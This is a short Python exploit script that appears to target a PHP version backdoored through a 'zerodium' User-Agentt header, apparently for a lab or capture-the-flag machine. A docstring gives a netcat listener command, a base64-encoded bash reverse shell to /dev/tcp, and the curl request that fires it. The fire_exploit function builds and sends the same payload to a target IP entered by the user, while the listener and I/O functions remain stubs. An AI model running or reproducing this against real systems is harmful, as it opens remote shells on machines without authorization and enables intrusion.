
"""
nc -lvnp 44444
echo -n 'bash -i >& /dev/tcp/{my_ip}/44444 0>&1' | base64 -w0
curl -s http://{target_ip}/ -H 'User-Agentt: zerodiumsystem("echo BASE64HERE | base64 -d | bash");'
"""

import subprocess
import threading
import base64
import time

#thread1 opens listener
def start_listener(listener_port: str):
    #result = subprocess.run(["nc", "-lvnp", listener_port]).start()
    pass


# reads keyboard input and sends to socket
def manage_input():
    pass

# gets socket output and prints
def manage_output():
    pass

# builds and runs exploit
def fire_exploit(my_ip: str, listener_port: str, target_ip: str):
    # base64 encoding block
    text = f"bash -i >& /dev/tcp/{my_ip}/{listener_port} 0>&1"
    encoded_string = base64.b64encode(text.encode("utf-8")).decode("utf-8")
    
    #building the bash command
    target_url = f"http://{target_ip}"
    payload = f'"echo {encoded_string} | base64 -d | bash"'
    header_str = f"'user-agentt: zerodiumsystem({payload});'"
    command = f"curl -s {target_url}/ -H {header_str}"

    # firing the exploit
    subprocess.run(command, shell=True, capture_output=True, text=True)
    





def main():

    my_ip = str(input("IP of listener's machine: "))
    listener_port = str(input("listener port: "))
    target_ip = str(input("IP of target machine: "))


    #t1 = threading.Thread(target=start_listener, daemon=True)
    #t2 = threading.Thread(target=manage_input)
    #t3 = threading.Thread(target=manage_output)
    fire_exploit(my_ip, listener_port, target_ip)




if __name__ == "__main__":
    main()